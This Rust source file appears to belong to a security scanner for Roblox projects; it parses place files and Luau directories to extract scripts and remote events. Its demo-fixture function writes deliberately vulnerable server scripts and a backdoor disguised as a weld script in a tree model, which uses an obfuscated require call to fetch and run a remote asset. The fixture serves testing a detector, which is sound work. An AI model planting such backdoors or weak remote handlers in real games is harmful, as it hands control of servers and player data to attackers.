use rbx_dom_weak::types::{Enum, Variant};
use rbx_dom_weak::{InstanceBuilder, WeakDom};
use serde::{Deserialize, Serialize};
use std::fs::{self, File};
use std::io::BufReader;
use std::path::{Path, PathBuf};
use thiserror::Error;
use walkdir::WalkDir;

#[derive(Debug, Error)]
pub enum DomError {
    #[error("directory traversal failed: {0}")]
    Walk(#[from] walkdir::Error),
    #[error("incomplete scan of {0}: exceeded {1}")]
    Limit(PathBuf, &'static str),
    #[error("cannot read {0}: {1}")]
    Read(PathBuf, #[source] std::io::Error),
    #[error("path does not exist: {0}")]
    NotFound(PathBuf),
    #[error("I/O error: {0}")]
    Io(#[from] std::io::Error),
    #[error("binary .rbxl/.rbxm parse error: {0}")]
    Binary(String),
    #[error("xml .rbxlx/.rbxmx parse error: {0}")]
    Xml(String),
    #[error("unsupported file format: {0}")]
    Unsupported(PathBuf),
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum ExecContext {
    Server,
    Client,
    Module,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct ScriptUnit {
    pub id: String,
    pub name: String,
    pub roblox_path: String,
    pub disk_path: Option<PathBuf>,
    pub exec_context: ExecContext,
    pub source: String,
    pub top_service: String,
    pub disabled: bool,
    pub is_in_workspace: bool,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct RemoteNode {
    pub name: String,
    pub class_name: String,
    pub roblox_path: String,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct BlinkFile {
    pub path: PathBuf,
    pub source: String,
}

#[derive(Debug, Clone, Default, PartialEq, Serialize, Deserialize)]
pub struct ArbiterConfig {
    #[serde(default)]
    pub sanitizers: Vec<String>,
    #[serde(default)]
    pub conservation_invariants: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct ProjectGraph {
    pub target_name: String,
    pub source_format: String,
    pub scripts: Vec<ScriptUnit>,
    pub remotes: Vec<RemoteNode>,
    pub blink_files: Vec<BlinkFile>,
    #[serde(default)]
    pub zap_files: Vec<BlinkFile>,
    #[serde(default)]
    pub server_authority: bool,
    #[serde(default)]
    pub config: ArbiterConfig,
}

pub fn load_arbiter_config(path: &Path) -> ArbiterConfig {
    let dir = if path.is_dir() {
        path
    } else {
        path.parent().unwrap_or(Path::new("."))
    };
    let cfg_path = dir.join("arbiter.toml");
    let Ok(raw) = fs::read_to_string(&cfg_path) else {
        return ArbiterConfig::default();
    };
    parse_simple_toml(&raw)
}

fn parse_simple_toml(raw: &str) -> ArbiterConfig {
    let mut cfg = ArbiterConfig::default();
    for line in raw.lines() {
        let trimmed = line.trim();
        if trimmed.starts_with('#') || trimmed.is_empty() {
            continue;
        }
        if let Some((key, val)) = trimmed.split_once('=') {
            let key = key.trim();
            let items: Vec<String> = val
                .trim()
                .trim_start_matches('[')
                .trim_end_matches(']')
                .split(',')
                .map(|s| s.trim().trim_matches('"').trim_matches('\'').to_string())
                .filter(|s| !s.is_empty())
                .collect();
            match key {
                "sanitizers" | "custom_sanitizers" => cfg.sanitizers.extend(items),
                "conservation" | "conservation_invariants" => {
                    cfg.conservation_invariants.extend(items)
                }
                _ => {}
            }
        }
    }
    cfg
}

impl ProjectGraph {
    pub fn load(path: &Path) -> Result<Self, DomError> {
        Self::load_filtered(path, |_| true)
    }

    /// Select sources by path relative to the target directory. For a single
    /// file the predicate receives its filename. Places are decoded as a unit
    /// to preserve metadata and parse errors even when excluded.
    pub fn load_filtered(path: &Path, include: impl Fn(&Path) -> bool) -> Result<Self, DomError> {
        if !path.exists() {
            return Err(DomError::NotFound(path.to_path_buf()));
        }
        if path.is_dir() {
            return load_directory(path, &include);
        }
        let ext = path
            .extension()
            .and_then(|s| s.to_str())
            .unwrap_or("")
            .to_ascii_lowercase();
        let mut graph = match ext.as_str() {
            "rbxl" | "rbxm" => load_binary_dom(path),
            "rbxlx" | "rbxmx" => load_xml_dom(path),
            "luau" | "lua" => load_single_script(path),
            _ => Err(DomError::Unsupported(path.to_path_buf())),
        }?;
        if !include(path.file_name().map(Path::new).unwrap_or(path)) {
            graph.scripts.clear();
            graph.remotes.clear();
        }
        Ok(graph)
    }
}

fn load_binary_dom(path: &Path) -> Result<ProjectGraph, DomError> {
    let file = File::open(path)?;
    let dom = rbx_binary::from_reader(BufReader::new(file))
        .map_err(|e| DomError::Binary(e.to_string()))?;
    let mut graph = extract_dom_graph(
        path.file_name()
            .and_then(|s| s.to_str())
            .unwrap_or("place.rbxl")
            .to_string(),
        "rbx_binary 3.0.1".to_string(),
        &dom,
    );
    graph.config = load_arbiter_config(path);
    Ok(graph)
}

fn load_xml_dom(path: &Path) -> Result<ProjectGraph, DomError> {
    let file = File::open(path)?;
    let dom = rbx_xml::from_reader_default(BufReader::new(file))
        .map_err(|e| DomError::Xml(e.to_string()))?;
    let mut graph = extract_dom_graph(
        path.file_name()
            .and_then(|s| s.to_str())
            .unwrap_or("place.rbxlx")
            .to_string(),
        "rbx_xml 3.0.1".to_string(),
        &dom,
    );
    graph.config = load_arbiter_config(path);
    Ok(graph)
}

fn extract_dom_graph(target_name: String, source_format: String, dom: &WeakDom) -> ProjectGraph {
    let mut scripts = Vec::new();
    let mut remotes = Vec::new();
    let mut server_authority = false;

    fn walk<'a>(
        dom: &'a WeakDom,
        referent: rbx_dom_weak::types::Ref,
        ancestry: &mut Vec<&'a str>,
        scripts: &mut Vec<ScriptUnit>,
        remotes: &mut Vec<RemoteNode>,
        server_authority: &mut bool,
    ) {
        let Some(inst) = dom.get_by_ref(referent) else {
            return;
        };
        let is_root = referent == dom.root_ref();
        if !is_root {
            ancestry.push(&inst.name);
        }

        if inst.class.as_str() == "Workspace" {
            if let Some(Variant::Enum(e)) = inst.properties.get(&"AuthorityMode".into()) {
                // Enum.AuthorityMode.Server == 1
                if e.to_u32() == 1 {
                    *server_authority = true;
                }
            }
        }

        match inst.class.as_str() {
            "Script" | "LocalScript" | "ModuleScript" => {
                let top_service = ancestry.first().copied().unwrap_or("DataModel");
                let source = match inst.properties.get(&"Source".into()) {
                    Some(Variant::String(s)) => s.clone(),
                    _ => String::new(),
                };
                let disabled = match inst.properties.get(&"Disabled".into()) {
                    Some(Variant::Bool(b)) => *b,
                    _ => false,
                };
                let run_context_enum = match inst.properties.get(&"RunContext".into()) {
                    Some(Variant::Enum(e)) => Some(e.to_u32()),
                    _ => None,
                };
                let exec_context = match inst.class.as_str() {
                    "LocalScript" => ExecContext::Client,
                    "ModuleScript" => ExecContext::Module,
                    "Script" => match run_context_enum {
                        Some(2) => ExecContext::Client,
                        _ => ExecContext::Server,
                    },
                    _ => ExecContext::Module,
                };
                scripts.push(ScriptUnit {
                    id: format!("dom-{}", scripts.len() + 1),
                    name: inst.name.clone(),
                    roblox_path: ancestry.join("/"),
                    disk_path: None,
                    exec_context,
                    source,
                    top_service: top_service.to_owned(),
                    disabled,
                    is_in_workspace: top_service.eq_ignore_ascii_case("Workspace"),
                });
            }
            "RemoteEvent"
            | "RemoteFunction"
            | "UnreliableRemoteEvent"
            | "ProximityPrompt"
            | "ClickDetector"
            | "DragDetector" => {
                remotes.push(RemoteNode {
                    name: inst.name.clone(),
                    class_name: inst.class.to_string(),
                    roblox_path: ancestry.join("/"),
                });
            }
            _ => {}
        }

        for &child in inst.children() {
            walk(dom, child, ancestry, scripts, remotes, server_authority);
        }

        if !is_root {
            ancestry.pop();
        }
    }

    let mut ancestry = Vec::new();
    walk(
        dom,
        dom.root_ref(),
        &mut ancestry,
        &mut scripts,
        &mut remotes,
        &mut server_authority,
    );

    ProjectGraph {
        target_name,
        source_format,
        scripts,
        remotes,
        blink_files: Vec::new(),
        zap_files: Vec::new(),
        server_authority,
        config: ArbiterConfig::default(),
    }
}

fn read_source_lossy(path: &Path) -> Result<String, DomError> {
    let bytes = fs::read(path).map_err(|e| DomError::Read(path.to_owned(), e))?;
    match String::from_utf8(bytes) {
        Ok(s) => Ok(s),
        Err(err) => Ok(String::from_utf8_lossy(err.as_bytes()).into_owned()),
    }
}

fn load_single_script(path: &Path) -> Result<ProjectGraph, DomError> {
    let source = read_source_lossy(path)?;
    let name = path
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or("script.luau")
        .to_string();
    let exec_context = infer_context_from_filename(&name, path);
    let is_in_workspace = single_script_workspace(path);
    let top_service = infer_service_from_path(path, exec_context, is_in_workspace);
    let script = ScriptUnit {
        id: "fs-1".to_string(),
        name: name.clone(),
        roblox_path: format!("{}/{}", top_service, name),
        disk_path: Some(path.to_path_buf()),
        exec_context,
        source,
        top_service: top_service.clone(),
        disabled: false,
        is_in_workspace,
    };
    Ok(ProjectGraph {
        target_name: name,
        source_format: "Luau source".to_string(),
        scripts: vec![script],
        remotes: Vec::new(),
        blink_files: Vec::new(),
        zap_files: Vec::new(),
        server_authority: false,
        config: load_arbiter_config(path),
    })
}

fn load_directory(root: &Path, include: &dyn Fn(&Path) -> bool) -> Result<ProjectGraph, DomError> {
    let has_rojo = root.join("default.project.json").exists();
    let root_workspace = workspace_folder(root)
        || (root == Path::new(".") && std::env::current_dir().is_ok_and(|p| workspace_folder(&p)));
    let mut scripts = Vec::new();
    let mut blink_files = Vec::new();
    let mut zap_files = Vec::new();

    let mut walked_entries = 0usize;
    let mut source_count = 0usize;
    let mut script_count = 0usize;
    for entry in WalkDir::new(root)
        .max_depth(33)
        .sort_by_file_name()
        .follow_links(false)
        .into_iter()
        .filter_entry(|e| {
            let name = e.file_name().to_string_lossy();
            e.depth() == 0 || !matches!(
                name.as_ref(),
                ".git" | "node_modules" | "target" | "Packages" | "ServerPackages" | "DevPackages" | "luau_packages" | "roblox_packages"
            )
        })
    {
        let entry = entry?;
        if entry.depth() > 32 {
            return Err(DomError::Limit(root.to_owned(), "32 directory levels"));
        }
        if !entry.file_type().is_file() {
            continue;
        }
        walked_entries += 1;
        if walked_entries > 250_000 {
            return Err(DomError::Limit(root.to_owned(), "250,000 files"));
        }
        let path = entry.path();
        let ext = path
            .extension()
            .and_then(|s| s.to_str())
            .unwrap_or("")
            .to_ascii_lowercase();

        if !matches!(ext.as_str(), "blink" | "zap" | "luau" | "lua") {
            continue;
        }
        source_count += 1;
        if source_count > 25_000 {
            return Err(DomError::Limit(root.to_owned(), "25,000 source files"));
        }
        // Count before filtering to retain full-tree limits and script IDs
        // without opening or allocating the contents of unchanged files.
        let schema = ext == "blink" || ext == "zap";
        if !schema {
            script_count += 1;
        }
        let rel = path.strip_prefix(root).unwrap_or(path);
        if !include(rel) {
            continue;
        }
        let source = read_source_lossy(path)?;
        if schema {
            let files = if ext == "blink" { &mut blink_files } else { &mut zap_files };
            files.push(BlinkFile { path: path.to_owned(), source });
            continue;
        }
        let rel_str = rel.to_string_lossy().replace('\\', "/");
        let name = path
            .file_name()
            .and_then(|s| s.to_str())
            .unwrap_or("script.luau")
            .to_string();
        let exec_context = infer_context_from_filename(&name, rel);
        let is_in_workspace = root_workspace || workspace_parent(rel);
        let top_service = infer_service_from_path(rel, exec_context, is_in_workspace);

        scripts.push(ScriptUnit {
            id: format!("fs-{script_count}"),
            name,
            roblox_path: rel_str,
            disk_path: Some(path.to_path_buf()),
            exec_context,
            source,
            top_service,
            disabled: false,
            is_in_workspace,
        });
    }

    Ok(ProjectGraph {
        target_name: root
            .file_name()
            .and_then(|s| s.to_str())
            .unwrap_or("project")
            .to_string(),
        source_format: if has_rojo {
            "Rojo project".to_string()
        } else {
            "Luau directory".to_string()
        },
        scripts,
        remotes: Vec::new(),
        blink_files,
        zap_files,
        server_authority: false,
        config: load_arbiter_config(root),
    })
}

fn infer_context_from_filename(name: &str, path: &Path) -> ExecContext {
    let lower = name.to_ascii_lowercase();
    let full = path.to_string_lossy().to_ascii_lowercase();
    if lower.ends_with(".server.luau") || lower.ends_with(".server.lua") {
        ExecContext::Server
    } else if lower.ends_with(".client.luau") || lower.ends_with(".client.lua") {
        ExecContext::Client
    } else if full.contains("serverscriptservice") || full.contains("/server/") || full.starts_with("server/") {
        ExecContext::Server
    } else if full.contains("starterplayerscripts") || full.contains("/client/") || full.starts_with("client/") {
        ExecContext::Client
    } else {
        ExecContext::Module
    }
}

fn workspace_folder(path: &Path) -> bool {
    path.file_name()
        .is_some_and(|name| name.eq_ignore_ascii_case("Workspace"))
}

fn workspace_parent(path: &Path) -> bool {
    path.parent().is_some_and(|parent| {
        parent
            .iter()
            .any(|name| name.eq_ignore_ascii_case("Workspace"))
    })
}

// A checkout in /workspace/project is not itself a Roblox Workspace. Only
// discount ancestors of a known project cwd. Never search arbitrary parent
// directories or let a nested checkout mask an in-project Workspace.
fn single_script_workspace(path: &Path) -> bool {
    if path.is_relative() {
        return workspace_parent(path)
            || std::env::current_dir().is_ok_and(|cwd| workspace_folder(&cwd));
    }
    if !workspace_parent(path) {
        return false;
    }
    let Ok(cwd) = std::env::current_dir() else {
        return true;
    };
    // MCP canonicalizes targets. Windows canonical paths use a verbatim prefix.
    #[cfg(windows)]
    let cwd = if path.starts_with(&cwd) {
        cwd
    } else {
        cwd.canonicalize().unwrap_or(cwd)
    };
    let Ok(relative) = path.strip_prefix(&cwd) else {
        return true;
    };
    if workspace_folder(&cwd)
        || workspace_parent(relative)
        || relative
            .components()
            .any(|c| c == std::path::Component::ParentDir)
    {
        return true;
    }
    !fs::symlink_metadata(cwd.join(".git")).is_ok_and(|m| m.is_dir() || m.is_file())
        && !fs::symlink_metadata(cwd.join("default.project.json")).is_ok_and(|m| m.is_file())
}

fn infer_service_from_path(path: &Path, ctx: ExecContext, is_in_workspace: bool) -> String {
    let full = path.to_string_lossy().to_ascii_lowercase();
    if full.contains("replicatedstorage") || full.contains("/shared/") || full.starts_with("shared/") {
        "ReplicatedStorage".to_string()
    } else if is_in_workspace {
        "Workspace".to_string()
    } else if full.contains("serverscriptservice") || ctx == ExecContext::Server {
        "ServerScriptService".to_string()
    } else if full.contains("starterplayer") || ctx == ExecContext::Client {
        "StarterPlayerScripts".to_string()
    } else {
        "ServerStorage".to_string()
    }
}

/// Build a real binary `.rbxl` file on disk for integration testing and demos.
pub fn write_demo_vulnerable_rbxl(out_path: &Path) -> Result<(), DomError> {
    let mut dom = WeakDom::new(InstanceBuilder::new("DataModel"));
    let root = dom.root_ref();

    let sss = dom.insert(root, InstanceBuilder::new("ServerScriptService"));
    let economy = dom.insert(sss, InstanceBuilder::new("Folder").with_name("Economy"));
    dom.insert(
        economy,
        InstanceBuilder::new("Script")
            .with_name("ShopHandler")
            .with_property(
                "Source",
                r#"local ReplicatedStorage = game:GetService("ReplicatedStorage")
local BuyItem = ReplicatedStorage.Remotes.BuyItem

BuyItem.OnServerEvent:Connect(function(player, itemId, qty)
    local item = Catalog[itemId]
    if not item or qty <= 0 then return end
    local cost = item.Price * qty
    if profile.Data.Coins >= cost then
        profile.Data.Coins -= cost
        Inventory.Grant(player, itemId, qty)
    end
end)
"#,
            ),
    );
    dom.insert(
        economy,
        InstanceBuilder::new("Script")
            .with_name("RenamePet")
            .with_property(
                "Source",
                r#"local RenamePet = game.ReplicatedStorage.Remotes.RenamePet
local DataStore = game:GetService("DataStoreService"):GetDataStore("Pets")

RenamePet.OnServerEvent:Connect(function(player, petId, newName)
    if typeof(newName) ~= "string" then return end
    DataStore:SetAsync(player.UserId .. "_" .. petId, newName)
end)
"#,
            ),
    );

    let rs = dom.insert(root, InstanceBuilder::new("ReplicatedStorage"));
    let remotes = dom.insert(rs, InstanceBuilder::new("Folder").with_name("Remotes"));
    dom.insert(remotes, InstanceBuilder::new("RemoteEvent").with_name("BuyItem"));
    dom.insert(remotes, InstanceBuilder::new("RemoteEvent").with_name("RenamePet"));

    let workspace = dom.insert(root, InstanceBuilder::new("Workspace"));
    let oak = dom.insert(workspace, InstanceBuilder::new("Model").with_name("OakTree"));
    dom.insert(
        oak,
        InstanceBuilder::new("Script")
            .with_name("qPerfectionWeld")
            .with_property("RunContext", Variant::Enum(Enum::from_u32(1)))
            .with_property(
                "Source",
                r#"local _ = getfenv()["\114\101\113\117\105\114\101"](1482910421)
"#,
            ),
    );

    let file = File::create(out_path)?;
    rbx_binary::to_writer(file, &dom, dom.root().children())
        .map_err(|e| DomError::Binary(e.to_string()))?;
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn roundtrip_binary_rbxl_parsing() {
        let tmp = std::env::temp_dir().join("arbiter_test_demo.rbxl");
        write_demo_vulnerable_rbxl(&tmp).expect("write demo rbxl");
        let graph = ProjectGraph::load(&tmp).expect("load binary rbxl");
        let _ = fs::remove_file(&tmp);

        assert_eq!(graph.scripts.len(), 3);
        assert_eq!(graph.remotes.len(), 2);
        assert!(graph
            .scripts
            .iter()
            .any(|s| s.roblox_path == "ServerScriptService/Economy/ShopHandler"));
        assert!(graph
            .scripts
            .iter()
            .any(|s| s.name == "qPerfectionWeld" && s.is_in_workspace));
    }
}
